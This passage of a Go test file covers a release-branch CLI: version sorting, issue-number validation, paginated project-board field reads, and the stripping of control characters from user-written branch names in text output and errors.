		{version: "1.0.0", codename: "alpha"},
		{version: "1.0.0", codename: "beta"},
	}
	sortBranchesByVersionDesc(releases)
	// Both are 1.0.0 — sort is stable-ish but both should remain
	if len(releases) != 2 {
		t.Errorf("expected 2 releases, got %d", len(releases))
	}
	if releases[0].version != "1.0.0" || releases[1].version != "1.0.0" {
		t.Errorf("expected both 1.0.0, got %s and %s", releases[0].version, releases[1].version)
	}
}

func TestSortBranchesByVersionDesc_EmptyInput(t *testing.T) {
	var releases []branchInfo
	sortBranchesByVersionDesc(releases) // should not panic
	if len(releases) != 0 {
		t.Errorf("expected empty, got %d", len(releases))
	}
}

func TestSortBranchesByVersionDesc_SingleElement(t *testing.T) {
	releases := []branchInfo{{version: "1.0.0"}}
	sortBranchesByVersionDesc(releases)
	if releases[0].version != "1.0.0" {
		t.Errorf("expected 1.0.0, got %s", releases[0].version)
	}
}

// TestBranchAddRemove_RejectNonPositiveIntegerIssueNumber verifies that
// `branch add` and `branch remove` reject an argument that is not entirely a
// positive integer (#985). The parse error is returned before configuration
// is loaded or an API client is created, so no API call is made. The test runs
// from an empty temp directory, so a regression fails at config load instead
// of reaching the live API.
func TestBranchAddRemove_RejectNonPositiveIntegerIssueNumber(t *testing.T) {
	origDir, err := os.Getwd()
	if err != nil {
		t.Fatalf("failed to get working directory: %v", err)
	}
	if err := os.Chdir(t.TempDir()); err != nil {
		t.Fatalf("failed to chdir to temp dir: %v", err)
	}
	t.Cleanup(func() { _ = os.Chdir(origDir) })

	commands := map[string]func() *cobra.Command{
		"add":    newBranchAddCommand,
		"remove": newBranchRemoveCommand,
	}
	for name, newCmd := range commands {
		for _, arg := range []string{"123abc", "0", "-1"} {
			t.Run(name+"_"+arg, func(t *testing.T) {
				cmd := newCmd()
				// "--" ends flag parsing, so "-1" reaches the command as an argument
				cmd.SetArgs([]string{"--", arg})
				cmd.SetOut(&bytes.Buffer{})
				cmd.SetErr(&bytes.Buffer{})
				err := cmd.Execute()
				if err == nil {
					t.Fatalf("expected error for issue number %q, got nil", arg)
				}
				want := "invalid issue number: " + arg
				if err.Error() != want {
					t.Errorf("expected error %q (returned before any config or API access), got %q", want, err.Error())
				}
			})
		}
	}
}

// #1111: branch tracker titles are text other users can write, so no output or
// error that names a branch may carry their control characters.

// hostileBranchMock returns a mock with one active tracker whose branch name is
// hostileTitle.
func hostileBranchMock() *mockBranchClient {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{{ID: "TRACKER_1", Number: 9, Title: "Branch: " + hostileTitle}}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_5", Number: 5, Title: "Plain", State: "OPEN"}
	mock.projectItemID = "ITEM_5"
	mock.projectItemFieldValue = hostileTitle
	return mock
}

// hostilePrefixedMock is hostileBranchMock on a branch that can be tagged.
func hostilePrefixedMock() *mockBranchClient {
	mock := hostileBranchMock()
	mock.openIssues[0].Title = "Branch: release/" + hostileTitle
	mock.projectItemFieldValue = "release/" + hostileTitle
	return mock
}

func hostileBranchConfig() *config.Config {
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	return cfg
}

func TestErrMultipleActiveBranches_StripsControlCharsFromNames(t *testing.T) {
	err := errMultipleActiveBranches([]api.Issue{
		{Title: "Branch: " + hostileTitle},
		{Title: "Release: " + hostileTitle},
	})

	assertStrippedOutput(t, err.Error(), "Specify one: "+hostileTitleStripped+", "+hostileTitleStripped)
}

func TestRunBranchStartWithDeps_ActiveBranchErrorStripsControlChars(t *testing.T) {
	cmd, _ := newTestBranchCmd()

	err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: "next"}, hostileBranchConfig(), hostileBranchMock())

	if err == nil {
		t.Fatal("expected the active branch to be refused")
	}
	assertStrippedOutput(t, err.Error(), "active branch exists: Branch: "+hostileTitleStripped)
}

func TestRunBranchListWithDeps_StripsControlCharsFromNameAndCodename(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{{Number: 9, Title: "Branch: " + hostileTitle}}
	mock.closedIssues = []api.Issue{{Number: 8, Title: "Branch: v1 (" + hostileTitle + ")"}}
	cmd, buf := newTestBranchCmd()

	if err := runBranchListWithDeps(cmd, &branchListOptions{}, hostileBranchConfig(), mock); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// The columns are padded to the width of what is printed.
	assertStrippedOutput(t, buf.String(),
		fmt.Sprintf("%-12s %-15s #%-9d", hostileTitleStripped, "-", 9),
		fmt.Sprintf("%-12s %-15s #%-9d", "v1", hostileTitleStripped, 8))
}

func TestRunBranchCurrentWithDeps_TextStripsControlCharsFromName(t *testing.T) {
	cmd, buf := newTestBranchCmd()

	if err := runBranchCurrentWithDeps(cmd, &branchCurrentOptions{}, hostileBranchConfig(), hostileBranchMock()); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	assertStrippedOutput(t, buf.String(), "Current Branch: "+hostileTitleStripped+"\n")
}

func TestRunBranchAddWithDeps_StripsControlCharsFromNameButWritesItAsIs(t *testing.T) {
	mock := hostileBranchMock()
	cmd, buf := newTestBranchCmd()

	if err := runBranchAddWithDeps(cmd, &branchAddOptions{issueNumber: 5}, hostileBranchConfig(), mock); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	assertStrippedOutput(t, buf.String(), "Added #5 to release "+hostileTitleStripped+"\n")
	// Only the output is stripped; the field must still match the tracker.
	if len(mock.setFieldCalls) != 1 || mock.setFieldCalls[0].value != hostileTitle {
		t.Errorf("expected the branch field set to the name as received, got %+v", mock.setFieldCalls)
	}
}

func TestRunBranchRemoveWithDeps_StripsControlCharsFromName(t *testing.T) {
	cmd, buf := newTestBranchCmd()

	if err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 5}, hostileBranchConfig(), hostileBranchMock()); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	assertStrippedOutput(t, buf.String(), "Removed #5 from release "+hostileTitleStripped+"\n")
}

// branch close without an argument takes the name from the tracker title, so
// every line that repeats it, and every issue line, carries remote text.
func runHostileBranchClose(t *testing.T, mock *mockBranchClient, opts *branchCloseOptions) (string, error) {
	t.Helper()
	mock.subIssues = []api.SubIssue{{ID: "ISSUE_5", Number: 5, Title: "child " + hostileTitle, State: "OPEN"}}
	cfg := hostileBranchConfig()
	name, err := resolveCurrentBranch(cfg, mock)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	opts.branchName = name
	cmd, buf := newTestBranchCmd()
	err = runBranchCloseWithDeps(cmd, opts, cfg, mock)
	return buf.String(), err
}

func TestRunBranchCloseWithDeps_DryRunStripsControlChars(t *testing.T) {
	out, err := runHostileBranchClose(t, hostilePrefixedMock(), &branchCloseOptions{dryRun: true, tag: true})

	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	assertStrippedOutput(t, out,
		"Closing branch: release/"+hostileTitleStripped+"\n",
		"Would close branch: release/"+hostileTitleStripped+"\n",
		"  #5 - child "+hostileTitleStripped+"\n",
		"Would create git tag: "+hostileTitleStripped+"\n")
}

func TestRunBranchCloseWithDeps_CloseStripsControlChars(t *testing.T) {
	out, err := runHostileBranchClose(t, hostilePrefixedMock(), &branchCloseOptions{yes: true, tag: true})

	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	assertStrippedOutput(t, out,
		"  #5 - child "+hostileTitleStripped+"\n",
		"Branch closed: release/"+hostileTitleStripped+"\n",
		"Tag created: "+hostileTitleStripped+"\n")
}

// #1163: the other branch's name is text other users can write too.
func TestRunBranchCloseWithDeps_OtherBranchReportStripsControlChars(t *testing.T) {
	mock := hostilePrefixedMock()
	mock.projectItemFieldValue = "patch/" + hostileTitle

	out, err := runHostileBranchClose(t, mock, &branchCloseOptions{yes: true})

	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	assertStrippedOutput(t, out,
		"  #5 - child "+hostileTitleStripped+" (Branch: patch/"+hostileTitleStripped+")\n")
}

func TestRunBranchCloseWithDeps_PartialFailureErrorStripsControlChars(t *testing.T) {
	mock := hostileBranchMock()
	mock.removeLabelErr = errors.New("boom")

	_, err := runHostileBranchClose(t, mock, &branchCloseOptions{yes: true})

	if err == nil {
		t.Fatal("expected the label failure to be reported")
	}
	assertStrippedOutput(t, err.Error(), "closed branch "+hostileTitleStripped)
}

// A tracker title with a trailing space resolves to a name no tracker matches.
func TestRunBranchCloseWithDeps_NotFoundErrorStripsControlChars(t *testing.T) {
	mock := hostileBranchMock()
	mock.openIssues[0].Title += " "

	_, err := runHostileBranchClose(t, mock, &branchCloseOptions{yes: true})

	if err == nil {
		t.Fatal("expected the branch not to be found")
	}
	assertStrippedOutput(t, err.Error(), "branch not found: "+hostileTitleStripped)
}

func TestRunBranchReopenWithDeps_StripsControlCharsFromName(t *testing.T) {
	mock := setupMockForBranch()
	mock.closedIssues = []api.Issue{{ID: "TRACKER_1", Number: 9, Title: "Branch: " + hostileTitle}}
	cmd, buf := newTestBranchCmd()

	if err := runBranchReopenWithDeps(cmd, hostileTitle, hostileBranchConfig(), mock); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	assertStrippedOutput(t, buf.String(), "Reopened branch "+hostileTitleStripped+" (tracker #9)\n")
}

func TestRunBranchStartWithDeps_DryRunStripsControlCharsFromProjectTitle(t *testing.T) {
	mock := setupMockForBranch()
	mock.project.Title = "Board " + hostileTitle
	cmd, buf := newTestBranchCmd()

	opts := &branchStartOptions{branchName: "release/v1.2.0", dryRun: true}
	if err := runBranchStartWithDeps(cmd, opts, testBranchConfig(), mock); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	assertStrippedOutput(t, buf.String(), "  Project:    Board "+hostileTitleStripped+" (testowner #1)\n")
}

// Only text output is stripped: --json carries names and titles as received.
func TestRunBranchCurrentWithDeps_JSONKeepsNameAndTitlesAsReceived(t *testing.T) {
	mock := hostileBranchMock()
	mock.subIssues = []api.SubIssue{{Number: 5, Title: "child " + hostileTitle, State: "OPEN"}}
	cmd, buf := newTestBranchCmd()

	opts := &branchCurrentOptions{jsonSet: true, jsonFlag: "name,issues"}
	if err := runBranchCurrentWithDeps(cmd, opts, hostileBranchConfig(), mock); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	var got struct {
		Name   string                   `json:"name"`
		Issues []branchCurrentIssueJSON `json:"issues"`
	}
	if err := json.Unmarshal(buf.Bytes(), &got); err != nil {
		t.Fatalf("invalid JSON: %v: %q", err, buf.String())
	}
	if got.Name != hostileTitle {
		t.Errorf("JSON name changed: %q", got.Name)
	}
	if len(got.Issues) != 1 || got.Issues[0].Title != "child "+hostileTitle {
		t.Errorf("JSON title changed: %+v", got.Issues)
	}
}

// realTagClient tags through the real client, which refuses a hostile name
// before it runs git and quotes that name in its error.
type realTagClient struct{ *mockBranchClient }

func (realTagClient) GitTag(tag, message string) error {
	return (&api.Client{}).GitTag(tag, message)
}

func TestRunBranchCloseWithDeps_TagErrorStripsControlChars(t *testing.T) {
	mock := hostilePrefixedMock()
	cmd, _ := newTestBranchCmd()

	opts := &branchCloseOptions{branchName: "release/" + hostileTitle, yes: true, tag: true}
	err := runBranchCloseWithDeps(cmd, opts, hostileBranchConfig(), realTagClient{mock})

	if err == nil {
		t.Fatal("expected the tag name to be refused")
	}
	assertStrippedOutput(t, err.Error(),
		"failed to create git tag: invalid tag name: git ref name contains invalid characters: "+hostileTitleStripped)
}

// pagedBoardClient reads project items through the real API client, from a
// board whose item for #41 holds its Branch value past the first 20 field
// values (#1166). Everything else is the mock.
type pagedBoardClient struct {
	*mockBranchClient
	board *api.Client
}

func (c pagedBoardClient) GetProjectItemsByIssues(projectID string, refs []api.IssueRef) ([]api.ProjectItem, error) {
	return c.board.GetProjectItemsByIssues(projectID, refs)
}

// pagedSearchClient also searches the Branch field through the real API client.
type pagedSearchClient struct{ pagedBoardClient }

func (c pagedSearchClient) GetProjectItemsMinimal(projectID string, filter *api.ProjectItemsFilter) ([]api.MinimalProjectItem, error) {
	return c.board.GetProjectItemsMinimal(projectID, filter)
}

// newPagedBoardClient puts branch in the Branch value of #41. A non-empty
// refusal is the error the server answers the remaining values with.
func newPagedBoardClient(t *testing.T, mock *mockBranchClient, branch, refusal string) pagedBoardClient {
	t.Helper()
	filler := make([]string, 20)
	for i := range filler {
		filler[i] = fmt.Sprintf(`{"__typename":"ProjectV2ItemFieldSingleSelectValue","name":"x","field":{"name":"Filler %d"}}`, i+1)
	}
	// A server returns a connection's pageInfo only to a query that asks.
	firstPage := func(asked bool) string {
		info := ""
		if asked {
			info = `,"pageInfo":{"hasNextPage":true,"endCursor":"C20"}`
		}
		return `"fieldValues":{"nodes":[` + strings.Join(filler, ",") + `]` + info + `}`
	}
	answer := func(query string, variables map[string]interface{}) string {
		switch {
		case variables["itemId"] == "ITEM_1" && variables["cursor"] == "C20":
			if refusal != "" {
				return fmt.Sprintf(`{"errors":[{"message":%q}]}`, refusal)
			}
			return fmt.Sprintf(`{"data":{"node":{"fieldValues":{"nodes":[{"__typename":"ProjectV2ItemIssueFieldValue",`+
				`"field":{"name":"Branch"},"issueFieldValue":{"__typename":"IssueFieldTextValue","value":%q}}],`+
				`"pageInfo":{"hasNextPage":false,"endCursor":"C21"}}}}}`, branch)
		case strings.Contains(query, "r0: repository"):
			return `{"data":{"r0":{"i0_0":{"id":"ISSUE_1","number":41,"title":"Moved away","state":"OPEN",` +
				`"repository":{"nameWithOwner":"testowner/testrepo"},"projectItems":{"nodes":[{"id":"ITEM_1",` +
				`"project":{"id":"PROJECT_1"},` + firstPage(strings.Contains(query, "pageInfo")) + `}]}}}}}`
		case strings.Contains(query, "query GetProjectItemsMinimal"):
			// The items' pageInfo is always asked for, an item's only with
			// its id.
			asked := strings.Count(query, "pageInfo") == 2
			id := ""
			if asked {
				id = `"id":"ITEM_1",`
			}
			return `{"data":{"node":{"items":{"nodes":[{` + id + `"content":{"__typename":"Issue","id":"ISSUE_1","number":41,` +
				`"state":"OPEN","repository":{"nameWithOwner":"testowner/testrepo"}},` + firstPage(asked) +
				`}],"pageInfo":{"hasNextPage":false,"endCursor":""}}}}}`
		}
		return `{"errors":[{"message":"unexpected query"}]}`
	}

	api.SetTestTransport(roundTripFunc(func(r *http.Request) (*http.Response, error) {
		var request struct {
			Query     string                 `json:"query"`
			Variables map[string]interface{} `json:"variables"`
		}
		if err := json.NewDecoder(r.Body).Decode(&request); err != nil {
			return nil, err
		}
		return &http.Response{
			StatusCode: http.StatusOK,
			Header:     http.Header{"Content-Type": []string{"application/json"}},
			Body:       io.NopCloser(strings.NewReader(answer(request.Query, request.Variables))),
		}, nil
	}))
	api.SetTestAuthToken("test-token")
	t.Cleanup(func() {
		api.SetTestTransport(nil)
		api.SetTestAuthToken("")
	})
	board, err := api.NewClient()
	if err != nil {
		t.Fatalf("NewClient failed: %v", err)
	}
	return pagedBoardClient{mockBranchClient: mock, board: board}
}

// orgBranchField is a Branch field that shows an organization issue field.
func orgBranchField() api.ProjectField {
	return api.ProjectField{Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1", DataType: "TEXT"}}
}

func TestRunBranchCloseWithDeps_LeavesSubIssueWhoseBranchIsPastTheFirstFieldValues(t *testing.T) {
	mock := issueFieldMock(orgBranchField(), "")
	client := newPagedBoardClient(t, mock, "patch/v1.1.1", "")
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), client)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 {
		t.Errorf("Expected #41 unchanged, got writes %v and label removals %+v", fieldWrites(mock), mock.removeLabelCalls)
	}
	if want := "  #41 - Moved away (Branch: patch/v1.1.1)\n"; !strings.Contains(buf.String(), want) {
		t.Errorf("Expected output to contain %q, got %q", want, buf.String())
	}
}

// A remaining page that cannot be read may name another branch.
func TestRunBranchCloseWithDeps_UnreadableRemainingFieldValuesHoldTheClose(t *testing.T) {
	mock := issueFieldMock(orgBranchField(), "")
	client := newPagedBoardClient(t, mock, "patch/v1.1.1", "values refused")
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), client)

	if err == nil || !strings.Contains(err.Error(), "remaining field values of project item ITEM_1: GraphQL errors: values refused") {
		t.Fatalf("Expected an error naming the failure, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 || len(mock.closeIssueCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v close=%+v",
			mock.setFieldCalls, mock.removeLabelCalls, mock.closeIssueCalls)
	}
}

// branch add can fail after setting the Branch field, leaving no sub-issue link.
func TestRunBranchCloseWithDeps_FindsUnlinkedIssueWhoseBranchIsPastTheFirstFieldValues(t *testing.T) {
	mock := issueFieldMock(orgBranchField(), "")
	mock.subIssues = nil
	client := pagedSearchClient{newPagedBoardClient(t, mock, "release/v1.2.0", "")}
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), client)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if got, want := fieldWrites(mock), []string{"ITEM_1 Status=Backlog", "ITEM_1 Branch="}; !slices.Equal(got, want) {
		t.Errorf("Expected writes %v, got %v", want, got)
	}
}

// The search cannot say which branch an item is on without all its values.
func TestRunBranchCloseWithDeps_UnreadableRemainingFieldValuesStopTheSearch(t *testing.T) {
	mock := issueFieldMock(orgBranchField(), "")
	mock.subIssues = nil
	client := pagedSearchClient{newPagedBoardClient(t, mock, "release/v1.2.0", "values refused")}
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), client)

	if err == nil || !strings.Contains(err.Error(), "remaining field values of project item ITEM_1: GraphQL errors: values refused") {
		t.Fatalf("Expected an error naming the failure, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 || len(mock.closeIssueCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v close=%+v",
			mock.setFieldCalls, mock.removeLabelCalls, mock.closeIssueCalls)
	}
}
